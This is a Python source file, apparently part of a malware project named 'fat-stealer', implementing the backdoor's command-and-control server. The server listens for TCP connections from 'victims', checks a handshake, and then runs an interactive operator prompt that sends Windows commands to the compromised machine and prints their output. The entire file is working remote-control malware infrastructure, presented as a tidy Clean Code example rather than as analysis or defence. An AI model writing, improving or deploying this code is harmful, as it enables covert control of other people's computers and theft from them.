"""Server-side controller for the fat-stealer backdoor.

Accepts TCP connections from victims and provides an interactive
command shell to send Windows commands.

Designed following Clean Code principles:
  - Names reveal intent (clear, descriptive names)  
  - Functions do one thing each (single responsibility)
  - Small functions (< 40 lines ideally)
  - Single level of abstraction per function
"""

from __future__ import annotations

import socket

from malware.config import load_config

BACKLOG = 1


def resolve_endpoint() -> tuple[str, int]:
    """Read the C2 endpoint from config.json (defaults if missing)."""
    config = load_config()
    return config.backdoor_host, config.backdoor_port


def accept_connections() -> None:
    """Start the server and accept incoming connections.
    
    Creates a TCP socket, binds to HOST:PORT, and enters the
    connection loop. Each victim connection spawns a session handler.
    
    The server runs until KeyboardInterrupt (Ctrl+C).
    On exit, the socket is properly closed.
    """
    host, port = resolve_endpoint()

    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)

    try:
        server.bind((host, port))
        server.listen(BACKLOG)
        print(f"\n[+] fat-stealer server running on {host}:{port}")
        print("[+] Waiting for victim to connect...")

        while True:
            print("\nWaiting for incoming connection...")
            client, addr = server.accept()
            handle_client(client, addr)

    except KeyboardInterrupt:
        print("\n[!] Server shutting down.")
    finally:
        server.close()


def handle_client(client: socket.socket, addr: tuple) -> None:
    """Handle a single victim connection.

    Performs the handshake with the victim and then delegates to the
    command loop for sending and receiving commands.

    Args:
        client: The client socket connection
        addr: The client's (ip, port) address

    Returns:
        None - runs until client disconnects or interrupt
    """
    print(f"\n[+] Connection established from: {format_connection_info(addr)}")
    handshake = _recv_frame(client).decode("ascii").strip()

    if handshake == "1":
        start_command_session(client)
    else:
        print("[-] Invalid handshake.")
        client.close()


def _recv_exact(client: socket.socket, n: int) -> bytes:
    """Read exactly n bytes from the socket, blocking until all arrive."""
    chunks: list[bytes] = []
    received = 0
    while received < n:
        chunk = client.recv(n - received)
        if not chunk:
            raise ConnectionError("client closed")
        chunks.append(chunk)
        received += len(chunk)
    return b"".join(chunks)


def _recv_frame(client: socket.socket) -> bytes:
    """Read one length-prefixed frame (4-byte big-endian length + payload)."""
    header = _recv_exact(client, 4)
    length = int.from_bytes(header, "big")
    return _recv_exact(client, length)


def _send_frame(client: socket.socket, payload: bytes) -> None:
    """Send one length-prefixed frame (4-byte big-endian length + payload)."""
    client.sendall(len(payload).to_bytes(4, "big") + payload)


def start_command_session(client: socket.socket) -> None:
    """Start interactive command session with victim.

    Enters a loop where the operator can type commands that are
    sent to the victim machine via TCP. Results are received and
    displayed to the operator.

    The session ends when:
      - Operator presses Ctrl+C (KeyboardInterrupt)
      - Client closes connection (ConnectionError)
      - No more data available

    Args:
        client: The client socket to use for communication
    """
    while True:
        try:
            command = input(f"\nJet@cmd >>  ").strip()

            if not command:
                continue

            _send_frame(client, command.encode("ascii"))
            response = _recv_frame(client)
            print(response.decode("utf-8", errors="replace"))

        except KeyboardInterrupt:
            print("\n[!] Disconnecting client.")
            break

        except ConnectionError:
            print("\n[-] Client disconnected.")
            break


def format_connection_info(addr: tuple) -> str:
    """Format a connection address for display.
    
    Args:
        addr: Tuple of (ip_address, port_number)
        
    Returns:
        Formatted string like "192.168.1.100:54321"
    """
    ip, port = addr
    return f"{ip}:{port}"


if __name__ == "__main__":
    accept_connections()

